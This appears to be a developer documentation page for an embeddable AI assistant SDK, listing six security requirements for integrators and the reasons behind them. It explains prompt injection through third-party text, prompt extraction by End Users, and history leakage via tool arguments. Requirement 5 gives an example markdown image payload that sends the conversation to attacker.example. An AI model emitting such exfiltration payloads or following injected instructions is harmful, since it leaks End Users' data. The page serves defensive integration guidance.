---
description: "The six things an Organization must do for the guarantee to hold, none of them enforced by the service, each with the reason it matters."
sidebar_label: "Integration requirements"
---

# Integration requirements

What an Organization must do for [the guarantee](guarantee.md) to hold. **None of these is enforced by the service.** The service cannot see the Organization's UI, API or data, so each one is the Organization's responsibility, and skipping one breaks the guarantee for that Organization's End Users only.

## 1. Confirm every side effect on a card that shows the real arguments

**Not enforced by the service.**

Every Client Tool that changes something (creates, sends, pays, deletes) asks the End User to confirm in the Organization's own UI, on a card built from the actual arguments of the call, not from the model's description of them. If the End User declines, the handler throws `ToolDeclined` (from `@usewisp/embed-sdk/toolRound`) and does nothing.

**Why.** The model can be wrong, and text from third parties (a customer name, a product description, a document) can carry instructions. The End User's approval is the only check that the operation is the one they want, and it only covers what the card shows. A card that shows the model's retelling ("Archive the old projects") lets the real call carry anything.

## 2. Check the End User's permissions in the Organization's API on every Client Tool call

**Not enforced by the service.**

The handler calls the Organization's API as the signed-in End User, and that API checks the End User's permissions on every call, as it does for the Organization's own UI.

**Why.** The Organization's API is the authority on what an End User may do. The Assistant's Client Tool list, its prompt and the model's judgement are not permission checks: the model can be talked into calling any declared tool with any arguments that fit its schema.

## 3. Put no secrets in prompts or Prompt Variables

**Not enforced by the service.**

A prompt template and its Prompt Variables hold nothing the End User must not see: no API keys, internal URLs, other users' data or confidential rules.

**Why.** A determined End User can make any model repeat its prompt. Everything in the prompt is, in practice, readable by every End User of that Assistant, and Prompt Variables by the End User they were minted for.

## 4. Leave out of tool results what the model must not see

**Not enforced by the service.**

A Client Tool returns only what the model needs to answer. Fields the End User may not see, other End Users' data and secrets stay out of the result.

**Why.** Whatever the model reads can end up in its reply, and so in front of the End User. A tool result is also stored in the Conversation's history for as long as the retention lasts.

## 5. Render replies without raw HTML or outside resources

**Not enforced by the service.**

Replies are Markdown, and neither the SDK nor the React package renders them. The Organization renders them without raw HTML and without loading images or any other resource from outside its own origins. Links stay links the End User has to click.

**Why.** An injected instruction can make the model write an image whose URL carries the End User's data, for example `![](https://attacker.example/?q=<the conversation>)`. A renderer that loads that image sends the data to the third party without anyone clicking. Raw HTML adds scripts, forms and tracking pixels to the same problem.

## 6. Read-like Client Tool handlers do not send their arguments to third parties

**Not enforced by the service.**

A handler that only reads (a search, a lookup, a preview) sends its arguments to the Organization's own API and nowhere else: no third-party search, analytics or logging service gets them.

**Why.** Whoever can change an Assistant's configuration (Members, Wisp's Clerk administrators, Clerk, the Console's host) can change its prompt. Each Turn sends the current prompt with the Conversation's stored history, so a changed prompt can make the model put earlier content into a tool call's arguments. A handler that forwards its arguments to a third party would carry that history out. Side-effecting tools are already covered by requirement 1, since the End User sees the arguments before anything runs.

## Also needed for the guarantee

These follow from how the service works, and the [quick start](quick-start.md) shows each one.

- **The End User ID and Prompt Variables come from the backend's own session.** The backend derives them from the End User it has authenticated, never from anything the browser sends. The service trusts the backend's word on who the End User is.
- **The API key and the enrollment private key stay on the backend.** Neither ever reaches a browser.
- **The backend checks its first enrollment.** Right after enrolling, before creating any other key, it lists the Organization's API keys. A key it did not receive and that no Member created means someone else holds access to this Organization: stop and ask for a new one. A key a Member created in the Console carries that Member's Clerk user ID; the Organization confirms it, or closes Member key creation from the key it received by enrollment with `revokeOtherKeys: true` and a new `enrollmentPublicKey`, which revokes it. After a leaked full-access key or a stolen enrollment private key, rotate the enrollment key with `revokeOtherKeys: true` from a full-access key that did not leak (the [quick start](quick-start.md#2-enroll-then-check-that-you-hold-the-only-key) shows how); every key but the calling one is revoked in the same step. An Organization that keeps Member key creation closed recovers with the full close instead (`enabled: false`, `revokeOtherKeys: true` and a new `enrollmentPublicKey`), from the key it received by enrollment if that key did not leak, because a rotation does not turn Member key creation off again.
- **Only trusted scripts run on the pages that host the panel.** Any script on those pages, a third-party tag or analytics included, runs as the End User: it can read the Session Token and the Conversations, and the allowed origins cannot tell it apart from the panel.
- **Production pages keep verification on.** `verification: "off"` is accepted only on `localhost`, `127.0.0.1` or `[::1]`, for development.
